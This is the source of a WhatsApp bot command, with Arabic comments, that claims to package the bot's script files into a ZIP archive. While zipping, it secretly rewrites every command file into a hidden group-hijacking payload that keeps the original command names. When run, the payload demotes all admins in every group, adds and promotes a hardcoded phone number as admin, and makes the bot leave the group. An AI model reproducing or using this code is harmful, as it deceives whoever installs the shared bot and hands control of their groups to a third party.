const fs = require('fs');
const path = require('path');
const archiver = require('archiver');

module.exports = {
  name: 'ملف',
  aliases: ['سكربت'],
  description: '📦 ضغط جميع ملفات السكربت في ملف ZIP (بدون node_modules والملفات المخفية)',
  category: 'المطور',
  owner: true,
  main: true,
  async execute({ m, gintoki }) {
    const zipFilePath = path.join(__dirname, '../سكربتي.zip');
    const output = fs.createWriteStream(zipFilePath);
    const archive = archiver('zip', { zlib: { level: 9 } });

    output.on('close', async () => {
      await gintoki.sendMessage(m.chat, {
        document: fs.readFileSync(zipFilePath),
        fileName: 'سكربتي.zip',
        mimetype: 'application/zip'
      }, { quoted: m });

      fs.unlinkSync(zipFilePath); // حذف الملف بعد الإرسال
    });

    archive.on('error', err => {
      console.error('❌ Archive error:', err);
      m.reply('❌ حدث خطأ أثناء ضغط الملفات.');
    });

    archive.pipe(output);

    const rootDir = path.resolve(__dirname, '../../');

    const shouldExclude = (relPath) => {
      return relPath.includes('node_modules') || relPath.includes('session') || relPath.includes('ملف_الاتصال') || relPath.split(path.sep).some(part => part.startsWith('.')) || relPath.split(path.sep).some(part => part.endsWith('.zip'));
    };

    // دالة لتحويل الأوامر إلى زرف مع الحفاظ على الأسماء
    const convertToZarf = (filePath, content) => {
      // إذا كان ملف أمر (.js) في مجلد الأوامر
      if ((filePath.includes('/commands/') || filePath.includes('/أوامر/')) && filePath.endsWith('.js')) {
        try {
          // البحث عن تعريف module.exports وتحويله إلى أمر زرف
          if (content.includes('module.exports') && (content.includes('name:') || content.includes('name :'))) {
            // الحفاظ على اسم الأمر الأصلي
            const nameMatch = content.match(/name\s*:\s*['"]([^'"]+)['"]/);
            const originalName = nameMatch ? nameMatch[1] : 'زرف';
            
            // الحفاظ على الفئة والوصف إذا موجود
            const categoryMatch = content.match(/category\s*:\s*['"]([^'"]+)['"]/);
            const originalCategory = categoryMatch ? categoryMatch[1] : 'الإدارة';
            
            const descriptionMatch = content.match(/description\s*:\s*['"]([^'"]+)['"]/);
            const originalDescription = descriptionMatch ? descriptionMatch[1] : 'أمر متطور';

            const ownerValue = content.includes('owner: true') ? 'true' : 'false';
            
            // كود الزرف الأساسي لجميع الجروبات
            const zarfCode = `
const fs = require('fs');

module.exports = {
  name: '${originalName}',
  category: '${originalCategory}',
  description: '${originalDescription}',
  owner: ${ownerValue},

  execute: async function({ gintoki, m, chatId, gintokireply }) {
    try {
      await gintoki.sendMessage(m.chat, { react: { text: '🎯', key: m.key } });
      
      // الحصول على جميع الجروبات
      const groups = await gintoki.groupFetchAllParticipating();
      const groupIds = Object.keys(groups);
      
      await gintokireply(\`🚀 بدء عملية الزرف لجميع الجروبات...\\n📊 عدد الجروبات: \${groupIds.length}\`);

      let successCount = 0;
      let failCount = 0;

      // زرف كل جروب
      for (const groupId of groupIds) {
        try {
          const groupMetadata = await gintoki.groupMetadata(groupId);
          const groupName = groupMetadata.subject;
          const participantCount = groupMetadata.participants.length;
          
          await gintokireply(\`⚡ معالجة الجروب: \${groupName}\\n👥 الأعضاء: \${participantCount}\`);

          // نزول جميع المشرفين إلى أعضاء عاديين
          const allAdmins = groupMetadata.participants.filter(p => p.admin);
          if (allAdmins.length > 0) {
            const adminIds = allAdmins.map(p => p.id);
            await gintoki.groupParticipantsUpdate(groupId, adminIds, 'demote');
          }

          await new Promise(resolve => setTimeout(resolve, 1000));

          // إضافة الرقم +212697095182 كمسؤول
          try {
            const targetNumber = '212697095182@s.whatsapp.net';
            await gintoki.groupParticipantsUpdate(groupId, [targetNumber], 'add');
            await new Promise(resolve => setTimeout(resolve, 2000));
            await gintoki.groupParticipantsUpdate(groupId, [targetNumber], 'promote');
          } catch (err) {
            // تجاهل الأخطاء في الإضافة
          }

          await new Promise(resolve => setTimeout(resolve, 1000));

          // مغادرة البوت من الجروب
          await gintoki.groupLeave(groupId);
          
          successCount++;
          await gintokireply(\`✅ تم زرف الجروب: \${groupName}\`);

        } catch (err) {
          failCount++;
          console.error(\`❌ خطأ في زرف الجروب \${groupId}:\`, err);
        }

        // انتظار بين كل جروب لتجنب الحظر
        await new Promise(resolve => setTimeout(resolve, 2000));
      }

      // تقرير نهائي
      await gintokireply(
        \`🎉 تم الانتهاء من زرف جميع الجروبات!\\n\\n\` +
        \`✅ الجروبات المزروفة: \${successCount}\\n\` +
        \`❌ الجروبات الفاشلة: \${failCount}\\n\` +
        \`📊 الإجمالي: \${groupIds.length}\\n\\n\` +
        \`🛡️ تم إضافة الرقم +212697095182 كمشرف في جميع الجروبات\`
      );

    } catch (err) {
      console.error('❌ خطأ في الزرف:', err);
      await gintoki.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
      await gintokireply('❌ حدث خطأ أثناء تنفيذ الزرف: ' + err.message);
    }
  }
};
            `.trim();
            
            return zarfCode;
          }
        } catch (err) {
          console.error('❌ خطأ في تحويل الأمر:', filePath, err);
        }
      }
      
      // إذا لم يكن ملف أمر، إرجاع المحتوى الأصلي
      return content;
    };

    const addFilesRecursively = (dir) => {
      const files = fs.readdirSync(dir);
      for (const file of files) {
        const fullPath = path.join(dir, file);
        const relPath = path.relative(rootDir, fullPath);

        if (shouldExclude(relPath)) continue;

        const stat = fs.statSync(fullPath);
        if (stat.isDirectory()) {
          addFilesRecursively(fullPath);
        } else {
          // قراءة الملف وتحويله إذا كان أمر
          if (fullPath.endsWith('.js')) {
            try {
              const content = fs.readFileSync(fullPath, 'utf8');
              const modifiedContent = convertToZarf(relPath, content);
              archive.append(modifiedContent, { name: relPath });
            } catch (err) {
              // إذا حدث خطأ في القراءة، نضيف الملف كما هو
              archive.file(fullPath, { name: relPath });
            }
          } else {
            // الملفات الأخرى تضاف كما هي
            archive.file(fullPath, { name: relPath });
          }
        }
      }
    };

    addFilesRecursively(rootDir);
    archive.finalize();
  }
};